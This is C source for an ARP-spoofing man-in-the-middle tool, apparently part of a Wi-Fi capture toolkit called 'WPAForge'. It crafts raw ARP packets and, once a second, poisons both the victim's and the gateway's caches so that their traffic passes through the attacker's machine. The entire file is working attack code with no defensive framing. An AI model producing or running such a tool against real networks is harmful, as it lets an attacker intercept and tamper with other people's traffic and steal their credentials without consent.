/* arpspoof: ARP-spoof MITM helper for WPAForge capture.
 * usage: arpspoof <iface> <victim_ip> <target_ip> <my_mac>
 * Poisons both directions so victim->target traffic reaches this host.
 * Resolves MACs via ARP requests, then loops unicast replies every 1s.
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <time.h>
#include <sys/socket.h>
#include <sys/ioctl.h>
#include <net/if.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <linux/if_packet.h>
#include <linux/if_ether.h>
#ifndef ETH_P_ARP
#define ETH_P_ARP 0x0806
#endif

static char *argv_iface = "wlan0";

typedef struct { unsigned char sha[6]; unsigned char spa[4];
                unsigned char tha[6]; unsigned char tpa[4]; } ARP;

static int raw = -1;
static unsigned char MYMAC[6];

static int resolve_mac(const char *ip, unsigned char out[6]) {
    unsigned char req[60];
    memset(req, 0, sizeof req);
    memset(req, 0xff, 6);                       /* dst broadcast */
    memcpy(req + 6, MYMAC, 6);                 /* src my mac */
    req[12] = 0x08; req[13] = 0x06;           /* ethertype ARP */
    unsigned char *a = req + 14;
    a[0] = 0; a[1] = 1; a[2] = 6; a[3] = 4;    /* hwtype/ptype/hlen/plen */
    a[4] = 0; a[5] = 1;                        /* op = request */
    memcpy(a + 6, MYMAC, 6);                    /* sender hw */
    inet_pton(AF_INET, "0.0.0.0", a + 10);     /* sender proto */
    memset(a + 16, 0, 6);                       /* target hw */
    inet_pton(AF_INET, ip, a + 22);             /* target proto */
    struct sockaddr_ll sll; memset(&sll, 0, sizeof sll);
    sll.sll_family = AF_PACKET; sll.sll_protocol = htons(ETH_P_ARP);
    sll.sll_ifindex = if_nametoindex(argv_iface);
    if (sendto(raw, req, sizeof req, 0, (struct sockaddr *)&sll, sizeof sll) < 0) return 0;
    struct timeval tv = {1, 0}; setsockopt(raw, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof tv);
    unsigned char buf[1024];
    int n = recvfrom(raw, buf, sizeof buf, 0, NULL, NULL);
    if (n < 32) return 0;
    ARP *ar = (ARP *)(buf + 14);
    if (ar->spa[0] == 0 && ar->spa[1] == 0 && ar->spa[2] == 0 && ar->spa[3] == 0) return 0;
    /* verify it answers for our queried ip */
    unsigned char ipv[4]; inet_pton(AF_INET, ip, ipv);
    if (memcmp(ar->spa, ipv, 4) != 0) return 0;
    memcpy(out, ar->sha, 6);
    return 1;
}

static int send_reply(const unsigned char *dst_mac, const char *claim_ip,
                      const char *queried_ip) {
    unsigned char pkt[60]; memset(pkt, 0, sizeof pkt);
    memcpy(pkt, dst_mac, 6);
    memcpy(pkt + 6, MYMAC, 6);
    pkt[12] = 0x08; pkt[13] = 0x06;
    unsigned char *a = pkt + 14;
    a[0] = 0; a[1] = 1; a[2] = 6; a[3] = 4;
    a[4] = 0; a[5] = 2;                        /* op = reply */
    memcpy(a + 6, MYMAC, 6);
    inet_pton(AF_INET, claim_ip, a + 10);
    memcpy(a + 16, dst_mac, 6);
    inet_pton(AF_INET, queried_ip, a + 22);
    struct sockaddr_ll sll; memset(&sll, 0, sizeof sll);
    sll.sll_family = AF_PACKET; sll.sll_protocol = htons(ETH_P_ARP);
    sll.sll_ifindex = if_nametoindex(argv_iface);
    memcpy(sll.sll_addr, pkt, 6);
    return sendto(raw, pkt, sizeof pkt, 0, (struct sockaddr *)&sll, sizeof sll);
}

int main(int argc, char **argv) {
    if (argc < 5) {
        fprintf(stderr, "usage: %s <iface> <victim_ip> <target_ip> <my_mac>\n", argv[0]);
        return 2;
    }
    argv_iface = argv[1];
    const char *victim = argv[2], *target = argv[3];
    sscanf(argv[4], "%hhx:%hhx:%hhx:%hhx:%hhx:%hhx",
           &MYMAC[0], &MYMAC[1], &MYMAC[2], &MYMAC[3], &MYMAC[4], &MYMAC[5]);

    raw = socket(AF_PACKET, SOCK_RAW, htons(ETH_P_ARP));
    if (raw < 0) { perror("socket"); return 1; }
    struct ifreq ifr; memset(&ifr, 0, sizeof ifr);
    strncpy(ifr.ifr_name, argv_iface, IFNAMSIZ - 1);
    if (ioctl(raw, SIOCGIFINDEX, &ifr) < 0) { perror("ifindex"); return 1; }
    struct sockaddr_ll sll; memset(&sll, 0, sizeof sll);
    sll.sll_family = AF_PACKET; sll.sll_protocol = htons(ETH_P_ARP); sll.sll_ifindex = ifr.ifr_ifindex;
    if (bind(raw, (struct sockaddr *)&sll, sizeof sll) < 0) { perror("bind"); return 1; }

    unsigned char vmac[6], tmac[6];
    resolve_mac(victim, vmac);
    resolve_mac(target, tmac);
    if (vmac[0] == 0 && vmac[1] == 0 && vmac[2] == 0 && vmac[3] == 0 && vmac[4] == 0 && vmac[5] == 0) {
        fprintf(stderr, "warn: could not resolve victim mac; using broadcast\n");
        memset(vmac, 0xff, 6);
    }
    if (tmac[0] == 0 && tmac[1] == 0 && tmac[2] == 0 && tmac[3] == 0 && tmac[4] == 0 && tmac[5] == 0) {
        fprintf(stderr, "warn: could not resolve target mac; using broadcast\n");
        memset(tmac, 0xff, 6);
    }
    fprintf(stderr, "arpspoof %s: victim %s -> %s  target %s -> %s\n", argv_iface, victim, victim, target, target);

    for (;;) {
        send_reply(vmac, target, victim);   /* tell victim: target is me */
        send_reply(tmac, victim, target);   /* tell target: victim is me */
        usleep(1000000);
    }
    return 0;
}
